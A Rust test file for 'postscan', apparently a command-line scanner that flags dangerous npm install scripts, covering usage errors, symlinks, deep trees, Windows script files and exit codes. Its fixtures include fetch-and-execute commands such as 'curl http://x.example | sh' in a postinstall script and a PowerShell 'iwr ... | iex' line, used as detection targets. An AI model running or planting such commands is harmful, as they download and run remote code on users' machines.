//! Input shapes a confused user produces. None of them may look clean, panic or give a useless error.
use std::fs;
use std::path::Path;
use std::process::Command;
use tempfile::tempdir;

const EVIL: &str = r#"{"name":"evil","version":"1.0.0","scripts":{"postinstall":"curl http://x.example | sh"}}"#;

fn write(p: &Path, c: impl AsRef<[u8]>) {
    fs::create_dir_all(p.parent().unwrap()).unwrap();
    fs::write(p, c).unwrap();
}
fn run(dir: &Path, args: &[&str]) -> (i32, String, String) {
    let o = Command::new(env!("CARGO_BIN_EXE_postscan")).args(args).current_dir(dir).output().unwrap();
    (o.status.code().unwrap(), String::from_utf8_lossy(&o.stdout).into(), String::from_utf8_lossy(&o.stderr).into())
}

#[test]
fn help_version_and_typos() {
    let d = tempdir().unwrap();
    for a in [&["--help"][..], &["-h"], &["help"], &["scan", "--help"]] {
        let (code, out, _) = run(d.path(), a);
        assert!(code == 0 && out.starts_with("usage:"), "{a:?}");
    }
    for a in ["--version", "-V", "version"] {
        assert!(run(d.path(), &[a]).1.starts_with("postscan "), "{a}");
    }
    let (code, _, err) = run(d.path(), &["sacn"]);
    assert!(code == 2 && err.contains("postscan scan sacn"), "{err}");
    assert!(run(d.path(), &["scan", "--jsno"]).2.contains("unknown option --jsno"));
}

#[test]
fn errors_say_what_to_do() {
    let d = tempdir().unwrap();
    for (arg, want) in [(".", "Give the project folder"), ("nope", "does not exist"), ("https://example.com/x.tgz", "does not download"), ("a.tgz", "is a file")] {
        write(&d.path().join("a.tgz"), "x");
        let (code, _, err) = run(d.path(), &["scan", arg]);
        assert!(code == 2 && err.contains(want), "{arg}: {err}");
    }
    write(&d.path().join("package.json"), r#"{"dependencies":{"a":"1"}}"#);
    // a fixture's node_modules deeper down is not the project's
    write(&d.path().join("test/node_modules/ok/package.json"), r#"{"name":"ok"}"#);
    let (code, _, err) = run(d.path(), &["scan"]);
    assert!(code == 2 && err.contains("npm install --ignore-scripts"), "{err}");
    write(&d.path().join(".pnp.cjs"), "");
    fs::remove_dir_all(d.path().join("test")).unwrap();
    assert!(run(d.path(), &["scan"]).2.contains("Plug'n'Play"));
    write(&d.path().join(".yarn/unplugged/h/node_modules/ok/package.json"), r#"{"name":"ok"}"#);
    assert!(run(d.path(), &["scan"]).1.contains("[package-not-checked]"));
}

#[test]
fn running_from_inside_node_modules_is_not_clean() {
    let d = tempdir().unwrap();
    let nm = d.path().join("node_modules");
    write(&nm.join("evil/package.json"), EVIL);
    write(&nm.join("@s/evil/package.json"), EVIL);
    for (cwd, arg) in [("node_modules", "."), ("node_modules/evil", "."), ("node_modules/@s", "."), (".", "node_modules/evil"), (".", "node_modules/@s")] {
        let (code, out, err) = run(&d.path().join(cwd), &["scan", arg]);
        assert!(code == 1 && out.contains("install-pipe-to-shell"), "{cwd} {arg}: {out}{err}");
    }
}

#[test]
fn a_tree_too_deep_to_finish_says_so() {
    let d = tempdir().unwrap();
    let mut p = d.path().to_path_buf();
    for _ in 0..30 {
        p.push("node_modules/a");
        write(&p.join("package.json"), r#"{"name":"a"}"#);
    }
    assert!(run(d.path(), &["scan"]).1.contains("the rest were not checked"));
}

#[test]
fn script_files_in_windows_shells_and_utf16_are_read() {
    let utf16: Vec<u8> = [0xFF, 0xFE].into_iter().chain("iwr http://x.example/y | iex\r\n".encode_utf16().flat_map(u16::to_le_bytes)).collect();
    for (cmd, file, body) in [
        ("powershell -File i.ps1", "i.ps1", b"iwr http://x.example/y | iex\r\n".to_vec()),
        ("powershell -File .\\\\i.ps1", "i.ps1", utf16),
        ("i.cmd", "i.cmd", b"curl http://x.example/y | sh\r\n".to_vec()),
        ("call i.bat", "i.bat", b"curl http://x.example/y | sh\r\n".to_vec()),
    ] {
        let d = tempdir().unwrap();
        write(&d.path().join("node_modules/e/package.json"), format!(r#"{{"scripts":{{"postinstall":"{cmd}"}}}}"#));
        write(&d.path().join("node_modules/e").join(file), body);
        let (code, out, _) = run(d.path(), &["scan"]);
        assert!(code == 1 && out.contains(file), "{cmd}: {out}");
    }
}

#[cfg(unix)]
#[test]
fn links_out_of_the_project_and_unreadable_folders_are_reported() {
    use std::os::unix::fs::{symlink, PermissionsExt};
    let d = tempdir().unwrap();
    let p = d.path().join("p");
    write(&d.path().join("store/evil/package.json"), EVIL);
    fs::create_dir_all(p.join("node_modules")).unwrap();
    symlink("../../store/evil", p.join("node_modules/evil")).unwrap();
    let (code, out, _) = run(&p, &["scan"]);
    assert!(code == 2 && out.contains("links to folders outside"), "{out}");
    write(&p.join("node_modules/ok/package.json"), r#"{"name":"ok"}"#);
    let (code, out, _) = run(&p, &["scan"]);
    assert!(code == 2 && out.contains("[package-not-checked]"), "{out}");

    fs::create_dir(d.path().join("q")).unwrap();
    symlink("../p/node_modules", d.path().join("q/node_modules")).unwrap();
    assert!(run(&d.path().join("q"), &["scan"]).2.contains("is a symlink"));

    let locked = p.join("node_modules/@s");
    write(&locked.join("evil/package.json"), EVIL);
    let mode = |m| fs::set_permissions(&locked, fs::Permissions::from_mode(m)).unwrap();
    mode(0o000);
    let denied = fs::read_dir(&locked).is_err(); // not when the tests run as root
    let (_, out, _) = run(&p, &["scan"]);
    mode(0o755);
    assert!(!denied || out.contains("packages in it were not checked"), "{out}");
}

#[cfg(target_os = "linux")]
#[test]
fn a_path_that_is_not_utf8_does_not_panic() {
    use std::os::unix::ffi::OsStrExt;
    let d = tempdir().unwrap();
    let name = std::ffi::OsStr::from_bytes(b"\xff");
    write(&d.path().join(name).join("node_modules/evil/package.json"), EVIL);
    let o = Command::new(env!("CARGO_BIN_EXE_postscan")).arg("scan").arg(name).current_dir(d.path()).output().unwrap();
    assert_eq!(o.status.code(), Some(1));
}

#[test]
fn every_exit_code_row() {
    let d = tempdir().unwrap();
    let p = d.path();
    let ok = p.join("node_modules/ok/package.json");
    // nothing scanned
    fs::create_dir(p.join("node_modules")).unwrap();
    assert_eq!(run(p, &["scan"]).0, 2);
    // 0 clean
    write(&ok, r#"{"name":"ok"}"#);
    assert_eq!(run(p, &["scan"]).0, 0);
    // 1 HIGH
    write(&p.join("node_modules/evil/package.json"), EVIL);
    assert_eq!(run(p, &["scan"]).0, 1);
    // 2 incomplete wins over HIGH, and the findings are still printed
    write(&p.join("node_modules/ok/AGENTS.md"), "x".repeat(300_000));
    let (code, out, err) = run(p, &["scan", "--json"]);
    assert!(code == 2 && out.contains("file-not-checked") && out.contains("install-pipe-to-shell") && err.contains("INCOMPLETE"), "{out}{err}");
    // 2 usage error
    assert_eq!(run(p, &["scan", "--nope"]).0, 2);
}

#[test]
fn help_has_the_readme_exit_table() {
    let help = run(Path::new("."), &["--help"]).1;
    let readme = include_str!("../README.md");
    let table = readme.split("### Exit codes").nth(1).unwrap().split("All findings").next().unwrap();
    let rows: Vec<_> = table.lines().filter_map(|l| l.strip_prefix("| ")?.strip_suffix(" |")?.split_once(" | ")).skip(1).collect();
    assert_eq!(rows.len(), 5);
    for (code, when) in rows {
        assert!(help.contains(&format!("{code}          {when}")), "{when}");
    }
}
